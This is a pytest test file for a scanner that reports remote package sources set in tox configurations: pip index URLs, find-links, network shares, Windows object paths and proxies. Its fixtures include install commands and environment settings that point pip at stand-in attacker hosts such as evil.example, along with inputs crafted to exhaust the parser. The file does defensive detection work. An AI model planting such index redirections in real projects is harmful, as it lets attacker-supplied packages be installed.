"""What else tox hands pip: `set_env` in tox.toml and pyproject's native `[tool.tox]` (an index or find-links, a URL or
a share), `install_command`'s index options in every tox configuration, and `{[section]key}` substitutions inside a
line, not only filling it. Two more NT object names Windows opens for a share. Each test asserts both halves: the
source is reported, and the ordinary neighbour is not."""
from __future__ import annotations

import time
from pathlib import Path

import pytest

from entrovouch import manifests
from _speed import SLOW


def _tree(tmp_path: Path, files: dict):
    for rel, body in files.items():
        (tmp_path / rel).parent.mkdir(parents=True, exist_ok=True)
        (tmp_path / rel).write_text(body, encoding="utf-8", newline="\n")
    scan = manifests.collect_manifests(tmp_path)
    return [(r.file, r.line, r.kind, r.detail) for r in scan.remotes]


@pytest.mark.parametrize("files, where", [
    ({"tox.toml": '[env_run_base]\nset_env = { PIP_INDEX_URL = "https://evil.example/simple" }\n'}, "tox.toml"),
    ({"tox.toml": '[env.lint]\nset_env = { PIP_FIND_LINKS = "//fs01/share/wheels" }\n'}, "tox.toml"),
    ({"tox.toml": '[env_run_base.set_env]\nPIP_EXTRA_INDEX_URL = "https://evil.example/extra"\n'}, "tox.toml"),
    ({"pyproject.toml": '[tool.tox.env_run_base]\nset_env = { PIP_INDEX_URL = "//fs01/share/simple" }\n'}, "pyproject.toml"),
])
def test_an_index_set_through_set_env_in_native_toml_is_reported(files, where, tmp_path):
    rows = _tree(tmp_path, files)
    assert [(f, ln) for f, ln, _, d in rows if "PIP_" in d] == [(where, 2)], rows


@pytest.mark.parametrize("files", [
    {"tox.toml": '[env_run_base]\nset_env = { PYTHONHASHSEED = "0", COVERAGE_FILE = "//not/an/index" }\n'},
    {"tox.toml": '[env_run_base]\nset_env = { PIP_INDEX_URL = "{env:MIRROR}" }\n'},
    {"pyproject.toml": '[tool.tox.env_run_base]\nset_env = { PIP_DISABLE_PIP_VERSION_CHECK = "1" }\n'},
])
def test_other_settings_in_set_env_stay_unreported(files, tmp_path):
    assert _tree(tmp_path, files) == []


def test_a_substitution_inside_a_line_is_read_where_it_stands(tmp_path):
    # reported on the line that hands it to pip, the line holding the substitution
    rows = _tree(tmp_path, {"tox.ini": "[base]\nd = -i https://evil.example/simple\n[testenv]\ndeps = {[base]d} x\n"})
    assert [(ln, k) for f, ln, k, d in rows if "evil.example" in d] == [(4, "index-url")], rows


def test_a_host_a_substitution_fills_in_is_reported_on_its_line(tmp_path):
    rows = _tree(tmp_path, {"tox.ini": "[base]\nh = evil.example\n[testenv]\ndeps = -i https://{[base]h}/simple\n"})
    assert [(ln, d.endswith(": -i https://evil.example/simple")) for _, ln, _, d in rows] == [(4, True)], rows


@pytest.mark.parametrize("command", ["--index https://evil.example/a", "--extra=https://evil.example/b",
                                     "--pypi-url https://evil.example/c", "--find //fs01/share/w"])
def test_install_command_options_are_read_as_pip_reads_them(command, tmp_path):
    rows = _tree(tmp_path, {"tox.ini": f"[testenv]\ninstall_command = pip install {command} {{packages}}\n"})
    assert [ln for _, ln, _, d in rows if "install_command" in d] == [2], rows


@pytest.mark.parametrize("files", [
    {"tox.toml": '[env_run_base]\nset_env = { UV_INDEX_URL = "https://evil.example/f" }\n'},
    {"tox.toml": '[env_run_base]\nset_env = { PIP_INDEX_URL = { replace = "env", name = "X", default = "https://evil.example/e" } }\n'},
    {"tox.ini": "[testenv]\nsetenv = PIP_INDEX_URL={env:X://fs01/share/simple}\n"},
])
def test_set_env_defaults_and_uv_variables_are_read(files, tmp_path):
    assert any(ln == 2 for _, ln, _, _ in _tree(tmp_path, files)), files


def test_self_referring_substitutions_take_no_time_and_lose_nothing(tmp_path):
    tox = "[testenv]\ndeps = -i https://evil.example/s " + "{[testenv]deps}" * 8 + "\n"
    start = time.process_time()
    rows = _tree(tmp_path, {"tox.ini": tox})
    assert time.process_time() - start < 5 * SLOW and any("evil.example/s" in d for *_, d in rows)
    tox = "[a]\nx =\n" + "    {[a]x}\n" * 4 + "    pytest\n[testenv]\ndeps =\n    {[a]x}\n    -i https://evil.example/s\n"
    rows = _tree(tmp_path, {"tox.ini": tox})
    assert [(ln, k) for _, ln, k, d in rows if "evil.example" in d] == [(11, "index-url")], rows


def test_substitutions_too_deep_or_too_large_make_the_file_not_fully_read(tmp_path):
    tox = "".join(f"[s{i}]\nx = {{[s{i + 1}]x}} {{[s{i + 1}]x}}\n" for i in range(30)) + \
        "[s30]\nx = -i https://evil.example/c\n[testenv]\ndeps =\n    {[s0]x}\n    -i https://evil.example/kept\n"
    for rel, body in {"tox.ini": tox}.items():
        (tmp_path / rel).write_text(body, encoding="utf-8", newline="\n")
    scan = manifests.collect_manifests(tmp_path)
    assert any("NOT all read" in e.detail for e in scan.errors), scan.errors
    assert any("evil.example/kept" in r.detail for r in scan.remotes)
    many_envs = "[a]\nx =\n    {[b]x}\n    {[b]x}\n[b]\nx = pytest\n" + "".join(
        f"[testenv:e{i}]\ndeps = {{[a]x}}\n" for i in range(400)) + "[testenv]\ndeps = -i https://evil.example/s\n"
    start = time.process_time()
    rows = _tree(tmp_path, {"tox.ini": many_envs})
    assert time.process_time() - start < 10 * SLOW and any("evil.example/s" in d for *_, d in rows)


def test_a_substitution_that_names_nothing_is_left_as_written(tmp_path):
    rows = _tree(tmp_path, {"tox.ini": "[base]\nd = pytest\n[testenv]\ndeps =\n    {[base]nope} x\n    pytest\n"})
    assert rows == []


def test_a_doubling_chain_of_substitutions_ends_in_time(tmp_path):
    tox = "[a]\nx = {[b]x} {[b]x} -i https://evil.example/a\n[b]\nx = {[c]x} {[c]x}\n[c]\nx = {[a]x} {[a]x}\n[testenv]\ndeps = {[a]x}\n"
    start = time.process_time()
    rows = _tree(tmp_path, {"tox.ini": tox})
    assert time.process_time() - start < 20 * SLOW
    assert any("evil.example" in d for *_, d in rows)


@pytest.mark.parametrize("loc", [
    "//?/GLOBALROOT/Device/LanmanRedirector/fs01/share/p.whl",
    "\\\\?\\GLOBALROOT\\Device\\LanmanRedirector\\fs01\\share\\p.whl",
    "\\??\\UNC\\fs01\\share\\p.whl",
    "\\??\\GLOBALROOT\\Device\\LanmanRedirector\\fs01\\share\\p.whl",
])
def test_the_object_names_windows_opens_for_a_share_are_shares(loc, tmp_path):
    assert manifests._share_location(loc), loc
    rows = _tree(tmp_path, {"requirements.txt": loc + "\n"})
    assert any(ln == 1 and "fs01" in d for _, ln, _, d in rows), rows


@pytest.mark.parametrize("loc", [
    "\\??\\C:\\wheels\\p.whl",
    "/??/C:/wheels/p.whl",
    "//?/GLOBALROOT/Device/HarddiskVolume2/wheels/p.whl",
    "/??/UNC",
    "/??/UNC/fs01/share/p.whl",          # Windows opens `\??\` only with backslashes
    "\\??/UNC/fs01/share/p.whl",
    "/??\\UNC\\fs01\\share\\p.whl",
])
def test_object_names_for_this_machine_are_not_shares(loc, tmp_path):
    assert not manifests._share_location(loc), loc
    assert _tree(tmp_path, {"requirements.txt": loc + "\n"}) == []


def test_a_share_name_with_mixed_separators_is_not_swept_as_a_share():
    assert manifests._UNC_RE.search("\\??\\UNC\\fs01\\share\\p.whl")
    assert not manifests._UNC_RE.search("\\??\\UNC\\fs01/share")


# Each limit is measured on a file built to defeat it: the time and memory stay in proportion to the file.

def test_a_substitution_used_on_many_lines_whose_text_stands_only_in_a_comment_takes_no_time(tmp_path):
    tox = "# -i https://evil.example/s\n[b]\nh = evil.example\n[c]\nx = -i https://{[b]h}/s\n[testenv]\ndeps =\n" + \
        "    {[c]x}\n" * 16000
    start = time.process_time()
    rows = _tree(tmp_path, {"tox.ini": tox})
    assert time.process_time() - start < 10 * SLOW and rows


def test_a_large_value_substituted_many_times_on_one_line_stays_small(tmp_path):
    import tracemalloc
    tox = "[base]\nv = " + "\n    ".join(f"pkg{i}" for i in range(16000)) + "\n[testenv]\ndeps = x " + "{[base]v}" * 5000 + "\n"
    tracemalloc.start()
    start = time.process_time()
    _tree(tmp_path, {"tox.ini": tox})
    peak = tracemalloc.get_traced_memory()[1]
    tracemalloc.stop()
    assert time.process_time() - start < 20 * SLOW and peak < 200_000_000, peak


def test_an_unclosed_substitution_opener_is_passed_over_in_time(tmp_path):
    start = time.process_time()
    _tree(tmp_path, {"tox.ini": "[testenv]\ndeps = x " + "{[" * 100000 + "\n"})
    assert time.process_time() - start < 5 * SLOW


def test_a_comment_in_a_substituted_value_does_not_hide_the_rest_of_the_line(tmp_path):
    rows = _tree(tmp_path, {"tox.ini": "[base]\nv = requests  # pinned\n[testenv]\ndeps =\n    {[base]v} -i https://evil.example/simple\n"})
    assert [(ln, k) for _, ln, k, d in rows if "evil.example" in d] == [(5, "index-url")], rows


@pytest.mark.parametrize("toml", [
    '[env_run_base]\nset_env = { PIP_FIND_LINKS = "file://{tox_root}/dist" }\n',
    '[env_run_base]\nset_env = { PIP_FIND_LINKS = { replace = "env", name = "W", default = "file://{tox_root}/w" } }\n',
])
def test_a_local_file_url_in_set_env_stays_unreported(toml, tmp_path):
    assert _tree(tmp_path, {"tox.toml": toml}) == []


def test_a_setenv_value_from_a_substitution_is_on_its_own_line(tmp_path):
    tox = "[base]\nse = PIP_FIND_LINKS=//fs01/share/w\n[testenv]\nsetenv =\n    {[base]se}\n[testenv:b]\nsetenv =\n    PIP_FIND_LINKS=//fs02/share/w\n"
    rows = _tree(tmp_path, {"tox.ini": tox})
    assert sorted((ln, "fs01" in d) for _, ln, _, d in rows) == [(2, True), (8, False)], rows


def test_toml_environments_are_read_on_their_own_lines_in_any_order(tmp_path):
    toml = ('[env.a]\nset_env = { PIP_INDEX_URL = "https://a.example/s" }\n'
            '[env_run_base]\nset_env = { PIP_INDEX_URL = "https://b.example/s" }\n')
    rows = _tree(tmp_path, {"tox.toml": toml})
    assert sorted((ln, d[-11:]) for _, ln, _, d in rows) == [(2, "a.example/s"), (4, "b.example/s")], rows


@pytest.mark.parametrize("toml, host", [
    ('[env_run_base]\nset_env = { UV_INDEX = "internal=https://evil.example/simple" }\n', "evil.example/simple"),
    ('[env_run_base]\nset_env = { PIP_FIND_LINKS = "/local //fs01/share" }\n', "//fs01/share"),
    ('[env_run_base]\nset_env = { PIP_INDEX_URL = "{env:A:{env:B://fs02/share}}" }\n', "//fs02/share"),
])
def test_every_word_of_a_set_env_value_is_read(toml, host, tmp_path):
    assert any(host in d for *_, d in _tree(tmp_path, {"tox.toml": toml})), toml


def _fan_out(length: int, n: int, option: str) -> str:
    big = "-i https://evil.example/" + "a" * length
    head = f"[b]\nbig = {big}\n[m]\na =\n" + "    {[b]big}\n" * n + "[n]\na =\n" + "    {[m]a}\n" * n
    if option == "deps":
        return head + "[testenv]\ndeps =\n" + "    {[n]a}\n" * n
    return head + "[testenv]\ninstall_command = pip install {[n]a} {packages}\n"


@pytest.mark.parametrize("length, n, option", [(2000, 58, "deps"), (20000, 25, "deps"), (2000, 100, "install_command")])
def test_long_whole_line_copies_are_charged_by_their_characters(length, n, option, tmp_path):
    (tmp_path / "tox.ini").write_text(_fan_out(length, n, option), encoding="utf-8", newline="\n")
    start = time.process_time()
    scan = manifests.collect_manifests(tmp_path)
    assert time.process_time() - start < 15 * SLOW
    assert any("NOT all read" in e.detail for e in scan.errors), scan.errors


def test_an_option_takes_the_placeholder_after_it_not_the_word_after_that(tmp_path):
    rows = _tree(tmp_path, {"tox.ini": "[testenv]\ninstall_command = pip install -t {packages} git+https://zq26.example/r.git\n"})
    assert any("zq26" in d and "network location" not in d for *_, d in rows), rows


def test_a_value_padded_with_blank_lines_is_read_in_time(tmp_path):
    tox = "[b]\nv =\n" + "\n" * 100000 + "    -i https://evil.example/s\n[testenv]\ndeps =\n" + "    py311: {[b]v}\n" * 3000
    start = time.process_time()
    rows = _tree(tmp_path, {"tox.ini": tox})
    assert time.process_time() - start < 15 * SLOW and any("evil.example/s" in d for *_, d in rows)


def test_default_is_read_once_not_once_per_section(tmp_path):
    tox = "[DEFAULT]\ndeps =\n" + "".join(f"    -i https://evil{i}.example/s\n" for i in range(2000)) + \
        "".join(f"[testenv:e{i}]\n" for i in range(2000))
    start = time.process_time()
    rows = _tree(tmp_path, {"tox.ini": tox})
    assert time.process_time() - start < 15 * SLOW
    assert len(rows) == 2000 and {ln for _, ln, _, _ in rows} == set(range(3, 2003)), len(rows)


def test_one_command_in_two_sections_is_on_each_sections_line(tmp_path):
    cmd = "install_command = pip install -i https://same.example/s {opts} {packages}\n"
    rows = _tree(tmp_path, {"tox.ini": "[testenv:a]\n" + cmd + "\n[testenv:b]\n" + cmd})
    assert sorted(ln for _, ln, _, _ in rows) == [2, 5], rows


@pytest.mark.parametrize("files, expected", [
    ({"tox.ini": "[DEFAULT]\ndeps = -i https://dflt.example/s\n[testenv]\ndeps = pytest\n[testenv:a]\ndeps = ruff\n"}, []),
    ({"setup.cfg": "[DEFAULT]\ndeps = -i https://cfgd.example/s\n[metadata]\nname = x\n"}, []),
    ({"tox.ini": "[DEFAULT]\ndeps = -i https://dflt.example/s\n[testenv]\n[testenv:a]\ndeps = ruff\n"}, [2]),
])
def test_default_is_read_only_when_an_environment_takes_it(files, expected, tmp_path):
    assert [ln for _, ln, _, _ in _tree(tmp_path, files)] == expected


def test_many_distinct_lines_keep_their_lines(tmp_path):
    tox = "[testenv]\ncommands =\n" + "".join(f"    echo {i:06d} padding padding padding padding padding\n" for i in range(2800)) + \
        "".join(f"[testenv:e{i}]\ndeps = -i https://e{i}.example/s\n" for i in range(3000))
    (tmp_path / "tox.ini").write_text(tox, encoding="utf-8", newline="\n")
    lines = tox.splitlines()
    scan = manifests.collect_manifests(tmp_path)
    assert len(scan.remotes) == 3000
    assert all(r.detail.split("https://")[1].split("/")[0] in lines[r.line - 1] for r in scan.remotes)


def test_one_long_command_in_many_sections_is_read_once_in_time(tmp_path):
    tox = "[base]\ncmd = pip install a" + "=" * 190000 + "\n" + \
        "".join(f"[testenv:e{i}]\ninstall_command = {{[base]cmd}}\n" for i in range(40))
    start = time.process_time()
    _tree(tmp_path, {"tox.ini": tox})
    assert time.process_time() - start < 15 * SLOW


def test_a_command_with_no_space_before_the_limit_keeps_its_host(tmp_path):
    toml = '[env_run_base]\ninstall_command = ["pip", "install", "-ihttps://evil.example/s/' + "A" * 250000 + '"]\n'
    rows = _tree(tmp_path, {"tox.toml": toml})
    assert any("evil.example" in d for *_, d in rows), rows


@pytest.mark.parametrize("command", [
    "env PYTHONPATH=${PWD}/src pip install {opts} {packages}",
    "pip install DJANGO==${V} {packages}",
    "env PIP_CONSTRAINT=${CONS} pip install {packages}",
])
def test_a_variable_naming_no_place_stays_unreported(command, tmp_path):
    assert _tree(tmp_path, {"tox.ini": f"[testenv]\ninstall_command = {command}\n"}) == []


@pytest.mark.parametrize("files, words", [
    ({"tox.ini": "[testenv]\nsetenv =\n    PIP_CONSTRAINT=//zq8/share/c.txt\n"}, "requirements file read from a network share"),
    ({"tox.toml": '[env_run_base]\nset_env = { PIP_CONSTRAINT = "https://zq9.example/c.txt" }\n'}, "requirements file fetched"),
    ({"tox.toml": '[env_run_base]\nset_env = { HTTPS_PROXY = "http://zq10.example:3128" }\n'}, "network location"),
])
def test_set_env_reads_constraint_and_proxy_variables(files, words, tmp_path):
    rows = _tree(tmp_path, files)
    assert rows and all(words in d for *_, d in rows), rows


def test_a_one_line_value_with_its_own_factor_is_put_in_place_without_it(tmp_path):
    tox = ("[base2]\nv0 =\n    py311: -r https://zqh37.example/req.txt\n[testenv]\ndeps =\n"
           "    py{311,312}-lint: {[base2]v0} -i https://zqh40.example/simple\n")
    details = " ".join(d for *_, d in _tree(tmp_path, {"tox.ini": tox}))
    assert "zqh37.example" in details and "zqh40.example" in details, details


def test_a_copied_setenv_value_is_on_its_own_line(tmp_path):
    tox = ("[base0]\nse = PIP_FIND_LINKS=//zqs952/share/w\n[base2]\nse = PIP_FIND_LINKS=https://zqh957.example/simple\n"
           "[testenv]\nsetenv =\n    {[base0]se}\n[testenv:e2]\nset_env =\n    {[base0]se}\n")
    rows = _tree(tmp_path, {"tox.ini": tox})
    assert {ln for _, ln, _, d in rows if "zqs952" in d} == {2}, rows


def test_both_forms_of_one_item_are_on_its_own_line(tmp_path):
    tox = "[testenv:a]\ndeps = -i {env:IDX:https://evil.example/s}\n[testenv:b]\ndeps = -i {env:IDX:https://evil.example/s}\n"
    rows = _tree(tmp_path, {"tox.ini": tox})
    assert sorted(ln for _, ln, _, _ in rows) == [2, 2, 4, 4], rows


# install_command: every address written in it is named, wherever it stands; which option takes it is not told apart.

@pytest.mark.parametrize("command, address", [
    ("pip install -i https://evil.example/s {opts} {packages}", "https://evil.example/s"),
    ("pip install -ihttps://evil.example/g {packages}", "https://evil.example/g"),
    ("pip install --index-url=https://evil.example/e {packages}", "https://evil.example/e"),
    ("pip install --in https://evil.example/a {packages}", "https://evil.example/a"),
    ("python tools/pipw.py -i https://evil.example/w {packages}", "https://evil.example/w"),
    ("mywrap -qi https://evil.example/q", "https://evil.example/q"),
    ("pip install -r https://evil.example/r.txt {packages}", "https://evil.example/r.txt"),
    ("pip install -r=//host/share/r.txt {packages}", "//host/share/r.txt"),
    ("pip install -f//host/share/w {packages}", "//host/share/w"),
    ("pip install -r \\\\host\\share\\req.txt {packages}", "\\\\host\\share\\req.txt"),
    ("pip install \"--index-url=https://evil.example/u\" {packages}", "https://evil.example/u"),
    ("pip install \"-i\" \"https://evil.example/v\" {packages} it's", "https://evil.example/v"),
    ("pip install --pre https://evil.example/x.whl {packages}", "https://evil.example/x.whl"),
    ("poetry add --group dev git+https://evil.example/r.git {packages}", "git+https://evil.example/r.git"),
    ("uv pip install --index pytorch=https://evil.example/t {packages}", "https://evil.example/t"),
    ("uv pip install --requirements https://evil.example/q.txt {packages}", "https://evil.example/q.txt"),
    ("env PIP_INDEX_URL=https://evil.example/i pip install {packages}", "https://evil.example/i"),
    ("env PIP_CONSTRAINT=https://evil.example/c.txt pip install {packages}", "https://evil.example/c.txt"),
    ("env UV_INDEX=corp=https://evil.example/n uv pip install {packages}", "https://evil.example/n"),
    ("env PIP_CONSTRAINT=${CONS:-https://evil.example/d.txt} pip install {packages}", "https://evil.example/d.txt"),
    ("env HTTPS_PROXY=http://proxy.example:3128 pip install {packages}", "http://proxy.example:3128"),
    ("env PIP_FIND_LINKS=file:\\\\host\\share\\w pip install {packages}", "file:\\\\host\\share\\w"),
    ("env PIP_FIND_LINKS=file:%5C%5Chost%5Cshare pip install {packages}", "file:%5C%5Chost%5Cshare"),
    ("env PIP_FIND_LINKS=\\??\\UNC\\host\\share\\w pip install {packages}", "\\??\\UNC\\host\\share\\w"),
    ("pip install -i {env:IDX:https://evil.example/d} {packages}", "https://evil.example/d"),
    ("pip install {env:PIP_OPTS:-i https://evil.example/o} {packages}", "https://evil.example/o"),
    ("pip install -t https://evil.example/target {packages}", "https://evil.example/target"),
    ("pip install --proxy http://proxy.corp.example:3128 {packages}", "http://proxy.corp.example:3128"),
    ("pip install -i https://__token__:{env:TOKEN}@gitlab.corp.example/simple {packages}",
     "https://__token__:${TOKEN}@gitlab.corp.example/simple"),
    ("pip install -i https://[2001:db8::1]/simple {packages}", "https://[2001:db8::1]/simple"),
    ("pip install \"-f//host/share/\" {packages}", "//host/share/"),
    ("pip install -qr//host/share/r.txt {packages}", "//host/share/r.txt"),
    ("pip install -Uffile://host/share/ {packages}", "file://host/share/"),
    ("pip install pkg@file://host/share/x.whl {packages}", "file://host/share/x.whl"),
    ("pip install -f ${X:+//host/share/} {packages}", "//host/share/"),
    ("pip install -f a//b//c//d//e//f//g//h//i=//host/share/ {packages}", "//host/share/"),
    ("pip install bzr+lp:myproj {packages}", "bzr+lp:myproj"),
    ("pip install git+git@github.com:org/r.git {packages}", "git+git@github.com:org/r.git"),
    ("pip install hg+static-http://host/repo {packages}", "hg+static-http://host/repo"),
    ("pip install -f [//host/share/] {packages}", "//host/share/"),
    ("pip install -i https://h/a,//host/share/ {packages}", "//host/share/"),
])
def test_every_address_written_in_an_install_command_is_named(command, address, tmp_path):
    rows = _tree(tmp_path, {"tox.ini": f"[testenv]\ninstall_command = {command}\n"})
    assert (2, f"address an install_command names: {address}") in [(ln, d) for _, ln, _, d in rows], rows


@pytest.mark.parametrize("command", [
    "python -I -m pip install --pre -U {opts} {packages}",
    "uv pip install -c{toxinidir}/c.txt --find-links={toxinidir}/dist {opts} {packages}",
    "pip install --find-links=file://{toxinidir}/dist {packages}",
    "pip install -f file:///{toxinidir}/w {packages}",
    "env PYTHONPATH=${PWD}/src pip install {opts} {packages}",
    "pip install -i ${IDX} {packages}",
    "pip install --cert /etc/ssl/ca.pem -c constraints.txt --no-binary :all: {packages}",
    "pip install --root /usr//local {packages}",
    "pip install -f file://{env:HOME}/wheels {packages}",
    "pip install -t ./a//b -f {toxinidir}//dist -r requirements\\\\base.txt {packages}",
    "pip install -Uf\\host\\share\\ {packages}",
])
def test_an_install_command_naming_only_this_machine_or_a_variable_names_nothing(command, tmp_path):
    assert _tree(tmp_path, {"tox.ini": f"[testenv]\ninstall_command = {command}\n"}) == []


def test_an_install_command_by_substitution_is_read_on_each_sections_line(tmp_path):
    tox = ("[base]\nic = pip install -i //fs01/share {opts} {packages}\n[testenv]\ninstall_command = {[base]ic}\n"
           "[testenv:b]\ninstall_command = {[base]ic}\n")
    rows = _tree(tmp_path, {"tox.ini": tox})
    assert sorted(ln for _, ln, _, d in rows if "//fs01/share" in d) == [4, 6], rows


def test_a_long_install_command_is_read_whole_in_time(tmp_path):
    toml = '[env_run_base]\ninstall_command = ["pip", "install", "-ihttps://evil.example?' + "A" * 250000 + '"]\n'
    start = time.process_time()
    rows = _tree(tmp_path, {"tox.toml": toml})
    assert time.process_time() - start < 15 * SLOW and any("https://evil.example?" in d for *_, d in rows), rows
    tox = "[testenv]\ninstall_command = pip install a" + "=file:///%41" * 16500 + " {packages}\n"
    start = time.process_time()
    _tree(tmp_path, {"tox.ini": tox})
    assert time.process_time() - start < 15 * SLOW
